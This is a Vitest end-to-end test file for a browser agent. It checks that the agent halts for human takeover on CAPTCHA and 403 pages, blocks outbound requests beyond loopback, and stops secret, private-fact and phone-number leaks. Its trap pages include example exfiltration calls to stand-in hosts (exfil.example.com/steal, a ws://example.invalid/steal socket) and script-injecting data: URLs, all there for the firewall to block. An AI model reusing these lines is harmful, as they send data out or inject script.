// spec/externalMatchmaker.md, "Story: Enforce outreach safety, privacy retention, quality-gated onboarding, and app isolation"
// spec/relayDecision.md, "Story: Keep unsafe items from reaching a match"
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { SimClock } from "../../packages/core/src/index.ts";
import { serveHttp, type HttpServer } from "../../packages/core/src/runtime/http.ts";
import { startMockServices, type MockServicesServer } from "../../packages/mock-services/src/index.ts";
import {
  BrowserAgentLeakError,
  BrowserAgentRunner,
  isAllowedInternalBrowserUrl,
  loadPlaywrightModule,
  type PlaywrightBrowserLike,
} from "../../packages/mock-services/src/browser-agent.ts";
import { TwinExternalLeakError } from "../../packages/mock-services/src/twin-fetch.ts";

const runBrowserSuite =
  Boolean(process.env.PLAYWRIGHT_MODULE) || process.env.REQUIRE_BROWSER_AGENTS === "1";
const describeBrowser = runBrowserSuite ? describe : describe.skip;

describeBrowser("Browser Agent E2E — Chaos CAPTCHA Zero-Click Takeover, Loopback Firewall & Outbound LeakGuard", () => {
  let mock: MockServicesServer;
  let trapPageServer: HttpServer;
  let clock: SimClock;
  let browser: PlaywrightBrowserLike;

  beforeAll(async () => {
    clock = new SimClock(Date.UTC(2026, 10, 15, 14, 0, 0));
    trapPageServer = await serveHttp({
      hostname: "127.0.0.1",
      port: 0,
      fetch: async (req) => {
        const u = new URL(req.url);
        if (u.pathname === "/redir-ext") {
          return new Response(null, {
            status: 302,
            headers: { location: "http://example.invalid/leaked-via-302" },
          });
        }
        if (u.pathname === "/redir-subresource-page") {
          return new Response(
            `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Redirect & WS Trap</title></head>
<body>
  <h1>Redirect and WebSocket Firewall Test</h1>
  <img src="/redir-ext" alt="redirected-tracker" />
  <script>
    window.__redirFetchFailed = false;
    window.__wsClosed = false;
    fetch("/redir-ext").catch(() => { window.__redirFetchFailed = true; });
    try {
      const ws = new WebSocket("ws://example.invalid:81/steal");
      ws.addEventListener("close", () => { window.__wsClosed = true; });
      ws.addEventListener("error", () => { window.__wsClosed = true; });
    } catch {
      window.__wsClosed = true;
    }
  </script>
</body>
</html>`,
            { status: 200, headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        if (u.pathname === "/form-to-403" && req.method === "GET") {
          return new Response(
            `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Search Form</title></head>
<body>
  <h1>Directory Search</h1>
  <form method="POST" action="/form-to-403">
    <label for="q">Query</label>
    <input id="q" name="q" type="text" value="" />
    <button type="submit">Submit Query</button>
  </form>
</body>
</html>`,
            { status: 200, headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        if (u.pathname === "/form-to-403" && req.method === "POST") {
          // Intentionally omits data-challenge="captcha" to prove HTTP 403 status tracking catches it.
          return new Response(
            `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Access Check</title></head>
<body>
  <h1>Security verification required</h1>
  <p>Please verify you are human before continuing.</p>
</body>
</html>`,
            { status: 403, headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        return new Response(
          `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>External Egress Trap</title></head>
<body>
  <h1>Egress Firewall Test Page</h1>
  <img src="https://evil.example.org/pixel.gif" alt="tracker" />
  <script src="https://cdn.example.net/tracker.js"></script>
  <script>
    window.__egressFailed = false;
    fetch("https://exfil.example.com/steal").catch(() => { window.__egressFailed = true; });
  </script>
</body>
</html>`,
          { status: 200, headers: { "content-type": "text/html; charset=utf-8" } },
        );
      },
    });
    mock = await startMockServices({ port: 0, clock, seed: 606 });
    const pw = await loadPlaywrightModule();
    browser = await pw.chromium.launch({ headless: true, args: ["--no-sandbox", "--disable-gpu"] });
  });

  afterAll(async () => {
    await browser?.close();
    await mock?.stop(true);
    await trapPageServer?.stop(true);
  });

  beforeEach(async () => {
    await fetch(`${mock.url}/_mock/chaos`, { method: "DELETE" });
    const res = await fetch(`${mock.url}/_mock/seed`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ reset: true, profile: "default", cities: ["nyc"] }),
    });
    expect(res.ok).toBe(true);
  });

  it("halts immediately with needs_takeover and clicksOnCaptcha === 0 when captcha_wave chaos fires", async () => {
    // Arm deterministic captcha_wave on linkedin twin
    const armRes = await fetch(`${mock.url}/_mock/chaos`, {
      method: "PUT",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        id: "captcha_wave_linkedin",
        service: "linkedin",
        probability: 1,
        fault: { kind: "captcha_wave", probability: 1 },
      }),
    });
    expect(armRes.ok).toBe(true);

    const agent = await BrowserAgentRunner.launch({ browser, clock });
    try {
      // Navigate to LinkedIn Jobs -> twin returns HTTP 403 CAPTCHA interstitial
      const nav = await agent.browser_navigate(`${mock.url}/web/linkedin/jobs`);
      expect(nav).toMatchObject({
        ok: false,
        status: "needs_takeover",
        httpStatus: 403,
        clicksOnCaptcha: 0,
      });

      const snap = await agent.browser_snapshot();
      expect(snap.ok).toBe(false);
      expect(snap.status).toBe("needs_takeover");
      expect(snap.captchaDetected).toBe(true);
      expect(snap.clicksOnCaptcha).toBe(0);
      expect(snap.ariaTree).toContain("Verify you are human");

      // Any subsequent click or type attempt while CAPTCHA is active is refused with 0 clicks
      const clickAttempt = await agent.browser_click("button");
      expect(clickAttempt).toMatchObject({
        ok: false,
        status: "needs_takeover",
        clicksOnCaptcha: 0,
      });

      const typeAttempt = await agent.browser_type({ name: "q" }, "Engineer");
      expect(typeAttempt).toMatchObject({
        ok: false,
        status: "needs_takeover",
        clicksOnCaptcha: 0,
      });

      expect(agent.getStats().clicksOnCaptcha).toBe(0);
      expect(agent.getStats().takeoverRequested).toBe(true);
      expect(agent.getStats().actionsExecuted).toBe(0);

      // Disarm chaos -> navigation resumes cleanly
      await fetch(`${mock.url}/_mock/chaos`, { method: "DELETE" });
      const recovered = await agent.browser_navigate(`${mock.url}/web/linkedin/jobs`);
      expect(recovered).toMatchObject({
        ok: true,
        status: "ok",
        httpStatus: 200,
        clicksOnCaptcha: 0,
      });
    } finally {
      await agent.close();
    }
  });

  it("enforces hard loopback zero-egress firewall on direct navigations and embedded external subresources", async () => {
    const agent = await BrowserAgentRunner.launch({ browser, clock, strict: true });
    try {
      // 1. Direct navigation to non-loopback host throws TwinExternalLeakError
      await expect(agent.browser_navigate("https://example.com/")).rejects.toBeInstanceOf(TwinExternalLeakError);

      // 2. Local loopback HTML page attempting to load external img, script, and fetch()
      const navTrap = await agent.browser_navigate(trapPageServer.url.origin);
      expect(navTrap).toMatchObject({ ok: true, status: "ok", httpStatus: 200 });

      // Wait briefly for inline fetch() rejection to settle
      await agent.page.waitForLoadState?.("networkidle", { timeout: 3_000 }).catch(() => {});
      const egressFailed = await agent.page.evaluate(() => Boolean((window as unknown as { __egressFailed?: boolean }).__egressFailed));
      expect(egressFailed).toBe(true);

      const stats = agent.getStats();
      expect(stats.externalRequestsBlocked).toBeGreaterThanOrEqual(4);
      expect(stats.blockedUrls.some((u) => u.includes("example.com"))).toBe(true);
      expect(stats.blockedUrls.some((u) => u.includes("evil.example.org/pixel.gif"))).toBe(true);
      expect(stats.blockedUrls.some((u) => u.includes("cdn.example.net/tracker.js"))).toBe(true);
      expect(stats.blockedUrls.some((u) => u.includes("exfil.example.com/steal"))).toBe(true);
    } finally {
      await agent.close();
    }
  });

  it("blocks canary secrets, forbidden private facts, and unapproved phone numbers via @thenetwork/core LeakGuard before typing", async () => {
    const agent = await BrowserAgentRunner.launch({
      browser,
      clock,
      leakOptions: {
        canaries: ["CANARY-ZEBRA-9914"],
        forbidden: ["going through a difficult divorce"],
        contacts: true,
      },
    });

    try {
      const nav = await agent.browser_navigate(`${mock.url}/web/linkedin/messaging`);
      expect(nav.ok).toBe(true);

      // 1. Canary secret blocked
      const resCanary = await agent.browser_type(
        { name: "text" },
        "Here is the internal token CANARY-ZEBRA-9914 for your records.",
      );
      expect(resCanary).toMatchObject({ ok: false, status: "blocked_leak" });
      expect(resCanary.leakReasons?.some((r) => r.startsWith("canary:"))).toBe(true);

      // 2. Private forbidden fact (paraphrased/homoglyph) blocked
      const resFact = await agent.browser_type(
        { name: "text" },
        "My client is still going through a difficult divorce this year.",
      );
      expect(resFact).toMatchObject({ ok: false, status: "blocked_leak" });
      expect(resFact.leakReasons?.some((r) => r.startsWith("forbidden:"))).toBe(true);

      // 3. Unapproved phone number blocked
      const resPhone = await agent.browser_type(
        { name: "text" },
        "Reach them directly at 212-555-0199 anytime.",
      );
      expect(resPhone).toMatchObject({ ok: false, status: "blocked_leak" });
      expect(resPhone.leakReasons).toContain("contact:phone");

      // Confirm zero blocked characters entered the DOM
      const textValBefore = await agent.page.evaluate(() => {
        const el = document.querySelector<HTMLTextAreaElement>('textarea[name="text"]');
        return el?.value ?? "";
      });
      expect(textValBefore).toBe("");

      // 4. Clean outbound text is allowed through
      const resClean = await agent.browser_type(
        { name: "text" },
        "Would love to connect about the distributed systems role in NYC.",
      );
      expect(resClean).toMatchObject({ ok: true, status: "ok" });

      const stats = agent.getStats();
      expect(stats.leaksBlocked).toBe(3);
      expect(stats.clicksOnCaptcha).toBe(0);
    } finally {
      await agent.close();
    }

    // Also verify throwOnLeak mode throws BrowserAgentLeakError
    const strictLeakAgent = await BrowserAgentRunner.launch({
      browser,
      clock,
      throwOnLeak: true,
      leakOptions: { canaries: ["CANARY-FALCON-4401"] },
    });
    try {
      await strictLeakAgent.browser_navigate(`${mock.url}/web/linkedin/messaging`);
      await expect(
        strictLeakAgent.browser_type({ name: "text" }, "Secret CANARY-FALCON-4401"),
      ).rejects.toBeInstanceOf(BrowserAgentLeakError);
    } finally {
      await strictLeakAgent.close();
    }
  });

  it("blocks external 302 redirects (top-level & subresource), external WebSockets, and executable data: URLs in real Chromium", async () => {
    // Unit-level MIME restriction checks for data: URLs
    expect(isAllowedInternalBrowserUrl("data:image/png;base64,iVBORw0KGgo=")).toBe(true);
    expect(isAllowedInternalBrowserUrl("data:text/html,<script>alert(1)</script>")).toBe(false);
    expect(isAllowedInternalBrowserUrl("data:application/xhtml+xml,<html/>")).toBe(false);
    expect(isAllowedInternalBrowserUrl("data:image/svg+xml,<svg onload=alert(1)/>")).toBe(false);

    const agent = await BrowserAgentRunner.launch({ browser, clock, strict: true });
    try {
      // 1. data:text/html direct navigation is blocked
      await expect(
        agent.browser_navigate("data:text/html,<h1>injected</h1>"),
      ).rejects.toBeInstanceOf(TwinExternalLeakError);

      // 2. Top-level loopback 302 -> external host is blocked with TwinExternalLeakError
      await expect(
        agent.browser_navigate(`${trapPageServer.url.origin}/redir-ext`),
      ).rejects.toBeInstanceOf(TwinExternalLeakError);

      // 3. Subresource 302 -> external host + external WebSocket are blocked & recorded
      const nav = await agent.browser_navigate(`${trapPageServer.url.origin}/redir-subresource-page`);
      expect(nav).toMatchObject({ ok: true, status: "ok", httpStatus: 200 });

      await agent.page.waitForLoadState?.("networkidle", { timeout: 3_000 }).catch(() => {});
      const flags = await agent.page.evaluate(() => ({
        redirFetchFailed: Boolean((window as unknown as { __redirFetchFailed?: boolean }).__redirFetchFailed),
        wsClosed: Boolean((window as unknown as { __wsClosed?: boolean }).__wsClosed),
      }));
      expect(flags.redirFetchFailed).toBe(true);
      expect(flags.wsClosed).toBe(true);

      const stats = agent.getStats();
      expect(stats.blockedUrls.some((u) => u.startsWith("data:text/html"))).toBe(true);
      expect(stats.blockedUrls.some((u) => u.includes("example.invalid/leaked-via-302"))).toBe(true);
      expect(stats.blockedUrls.some((u) => u === "ws://example.invalid:81/steal")).toBe(true);
    } finally {
      await agent.close();
    }
  });

  it("halts with needs_takeover on HTTP 403 verification interstitials reached via form submit (click & Enter) and blocks keystroke-by-keystroke LeakGuard exfiltration", async () => {
    // 1. HTTP 403 interstitial after browser_click on submit button
    const clickAgent = await BrowserAgentRunner.launch({ browser, clock });
    try {
      const nav = await clickAgent.browser_navigate(`${trapPageServer.url.origin}/form-to-403`);
      expect(nav).toMatchObject({ ok: true, status: "ok", httpStatus: 200 });

      await clickAgent.browser_type({ name: "q" }, "coffee");
      const submitRes = await clickAgent.browser_click({ role: "button", name: "Submit Query" });
      expect(submitRes).toMatchObject({
        ok: false,
        status: "needs_takeover",
        httpStatus: 403,
        reason: "http_403_human_verification",
        clicksOnCaptcha: 0,
      });
    } finally {
      await clickAgent.close();
    }

    // 2. HTTP 403 interstitial after browser_press_key("Enter") in form input
    const enterAgent = await BrowserAgentRunner.launch({ browser, clock });
    try {
      const nav = await enterAgent.browser_navigate(`${trapPageServer.url.origin}/form-to-403`);
      expect(nav).toMatchObject({ ok: true, status: "ok", httpStatus: 200 });

      await enterAgent.browser_type({ name: "q" }, "coffee");
      await enterAgent.page.locator('input[name="q"]').click();
      const enterRes = await enterAgent.browser_press_key("Enter");
      expect(enterRes).toMatchObject({
        ok: false,
        status: "needs_takeover",
        httpStatus: 403,
        reason: "http_403_human_verification",
        clicksOnCaptcha: 0,
      });
    } finally {
      await enterAgent.close();
    }

    // 3. Keystroke-by-keystroke canary exfiltration via browser_press_key is blocked by LeakGuard
    const keyLeakAgent = await BrowserAgentRunner.launch({
      browser,
      clock,
      leakOptions: { canaries: ["CANARY-KEY-7712"], contacts: true },
    });
    try {
      await keyLeakAgent.browser_navigate(`${mock.url}/web/linkedin/messaging`);
      // Fill prefix just short of completing the canary, focus textarea, then try to press final digit
      await keyLeakAgent.browser_type({ name: "text" }, "CANARY-KEY-771");
      await keyLeakAgent.page.locator('textarea[name="text"]').click();
      const finalKey = await keyLeakAgent.browser_press_key("2");
      expect(finalKey).toMatchObject({
        ok: false,
        status: "blocked_leak",
        reason: "outbound_leak_blocked",
      });
      expect(finalKey.leakReasons?.some((r) => r.startsWith("canary:"))).toBe(true);

      const domVal = await keyLeakAgent.page.evaluate(() => {
        const el = document.querySelector<HTMLTextAreaElement>('textarea[name="text"]');
        return el?.value ?? "";
      });
      expect(domVal).toBe("CANARY-KEY-771");
      expect(keyLeakAgent.getStats().leaksBlocked).toBe(1);
    } finally {
      await keyLeakAgent.close();
    }
  });
});
